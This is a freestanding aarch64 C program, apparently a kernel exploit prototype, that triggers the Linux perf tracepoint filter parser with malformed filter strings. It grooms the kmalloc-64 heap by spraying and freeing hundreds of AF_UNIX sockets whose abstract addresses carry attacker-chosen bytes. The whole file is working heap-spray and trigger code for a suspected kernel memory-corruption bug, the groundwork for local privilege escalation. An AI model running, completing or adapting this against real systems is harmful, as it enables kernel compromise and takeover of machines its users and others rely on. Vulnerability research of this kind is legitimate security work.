/* freestanding aarch64 perf tracepoint filter probe v2: AF_UNIX kmalloc-64 spray */
typedef unsigned long u64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;
typedef long i64;

static inline i64 sc6(i64 n, i64 a, i64 b, i64 c, i64 d, i64 e, i64 f)
{
    register i64 x8 asm("x8") = n;
    register i64 x0 asm("x0") = a;
    register i64 x1 asm("x1") = b;
    register i64 x2 asm("x2") = c;
    register i64 x3 asm("x3") = d;
    register i64 x4 asm("x4") = e;
    register i64 x5 asm("x5") = f;
    asm volatile("svc #0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5) : "memory");
    return x0;
}
static i64 sys_close(i64 fd) { return sc6(57, fd, 0, 0, 0, 0, 0); }
static i64 sys_write(i64 fd, const void *b, i64 n) { return sc6(64, fd, (i64)b, n, 0, 0, 0); }
static i64 sys_ioctl(i64 fd, u64 cmd, i64 arg) { return sc6(29, fd, cmd, arg, 0, 0, 0); }
static i64 sys_perf(i64 attr, i64 pid, i64 cpu, i64 group, u64 flags) { return sc6(241, attr, pid, cpu, group, flags, 0); }
static i64 sys_socket(i64 dom, i64 type, i64 proto) { return sc6(198, dom, type, proto, 0, 0, 0); }
static i64 sys_bind(i64 fd, const void *addr, i64 len) { return sc6(200, fd, (i64)addr, len, 0, 0, 0); }
static void sys_exit(i64 c) { sc6(93, c, 0, 0, 0, 0, 0); for (;;) {} }

static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static void puts(const char *s) { sys_write(1, s, slen(s)); }
static void putdec(i64 v)
{
    char b[24]; int i=23; b[i]=0; int neg=0; if(v<0){neg=1;v=-v;}
    if(!v) b[--i]='0';
    while(v){b[--i]='0'+(v%10);v/=10;}
    if(neg)b[--i]='-';
    puts(&b[i]);
}
static void nl(void){ puts("\n"); }

static char attr[256] __attribute__((aligned(8)));
static void zattr(void){ for(unsigned i=0;i<sizeof(attr);i++) attr[i]=0; }
static void w32(unsigned off,u32 v){ *(u32*)(attr+off)=v; }
static void w64(unsigned off,u64 v){ *(u64*)(attr+off)=v; }
static u64 r64(unsigned off){ return *(u64*)(attr+off); }
#define A_TYPE 0
#define A_SIZE 4
#define A_CONFIG 8
#define A_SAMPLE_PERIOD 16
#define A_FLAGS 40
#define ATTR_SIZE 120
static void flag(int bit, int on){ u64 f=r64(A_FLAGS); if(on) f|=(1ULL<<bit); else f&=~(1ULL<<bit); w64(A_FLAGS,f); }

#define PERF_EVENT_IOC_ENABLE  0x2400UL
#define PERF_EVENT_IOC_DISABLE 0x2401UL
#define PERF_EVENT_IOC_SET_FILTER 0x40082406UL
#define PERF_EVENT_IOC_ID 0x80082407UL

static i64 open_tp(u64 id)
{
    zattr();
    w32(A_TYPE, 2);
    w32(A_SIZE, ATTR_SIZE);
    w64(A_CONFIG, id);
    w64(A_SAMPLE_PERIOD, 0);
    flag(0, 1);
    flag(5, 1);
    return sys_perf((i64)attr, 0, -1, -1, 0);
}

static void try_filter(const char *s)
{
    i64 fd = open_tp(56);
    if (fd < 0) { puts("open_tp err="); putdec(-fd); nl(); return; }
    i64 r = sys_ioctl(fd, PERF_EVENT_IOC_SET_FILTER, (i64)s);
    puts("filter=["); puts(s); puts("] ret="); putdec(r);
    if (r < 0) { puts(" errno="); putdec(-r); }
    nl();
    sys_close(fd);
}

static void ioctl_basics(void)
{
    i64 fd = open_tp(56);
    if (fd < 0) { puts("basics open err="); putdec(-fd); nl(); return; }
    u64 id = 0;
    i64 r1 = sys_ioctl(fd, PERF_EVENT_IOC_ID, (i64)&id);
    puts("IOC_ID ret="); putdec(r1); if(r1==0){ puts(" id="); putdec((i64)id); } nl();
    i64 r2 = sys_ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    puts("ENABLE ret="); putdec(r2); nl();
    i64 r3 = sys_ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    puts("DISABLE ret="); putdec(r3); nl();
    sys_close(fd);
}

/* AF_UNIX abstract address, total kmalloc size 12+52 = 64 */
static unsigned char sa[128];
static int sockfds[900];
static int nsock = 0;

static void spray_unix(int n, u32 target, u32 when)
{
    int made = 0, bound = 0, fail = 0;
    for (int i = 0; i < n; i++) {
        int fd = (int)sys_socket(1 /*AF_UNIX*/, 2 /*SOCK_DGRAM*/, 0);
        if (fd < 0) { fail++; continue; }
        made++;
        for (int k = 0; k < 128; k++) sa[k] = 0;
        *(u16*)sa = 1; /* AF_UNIX */
        sa[2] = 0;     /* abstract */
        /* unique prefix in sun_path[1..33] = bytes 3..35 */
        u32 v = (u32)(i * 2654435761u) ^ (u32)made;
        for (int k = 0; k < 8; k++) sa[3 + k] = (unsigned char)(v >> (k * 8));
        for (int k = 8; k < 33; k++) sa[3 + k] = (unsigned char)(0x30 + ((i + k) % 64));
        /* fixed tail: sockaddr bytes 36..51 are sun_path[34..49] */
        *(u32*)(sa + 36) = target;
        *(u32*)(sa + 40) = when;
        for (int k = 44; k < 52; k++) sa[k] = 0x5a;
        i64 r = sys_bind(fd, sa, 52);
        if (r < 0) { fail++; sys_close(fd); continue; }
        bound++;
        if (nsock < 900) sockfds[nsock++] = fd;
        else sys_close(fd);
    }
    puts("spray made="); putdec(made); puts(" bound="); putdec(bound); puts(" fail="); putdec(fail); nl();
}

static void close_all(void)
{
    for (int i = 0; i < nsock; i++) sys_close(sockfds[i]);
    puts("closed "); putdec(nsock); nl();
    nsock = 0;
}

void _start(void)
{
    puts("filterprobe2 start\n");
    ioctl_basics();

    try_filter("common_pid == 1234567");
    try_filter("common_pid == 1 || common_pid == 2");
    try_filter("common_pid == 1 || common_pid == 2 &&");

    spray_unix(800, 7, 0);
    close_all();
    try_filter("common_pid == 1 || common_pid == 2 &&");

    /* second round: larger spray, trigger right after close */
    spray_unix(880, 7, 0);
    close_all();
    try_filter("common_pid == 1 || common_pid == 2 &&");

    puts("filterprobe2 done\n");
    sys_exit(0);
}
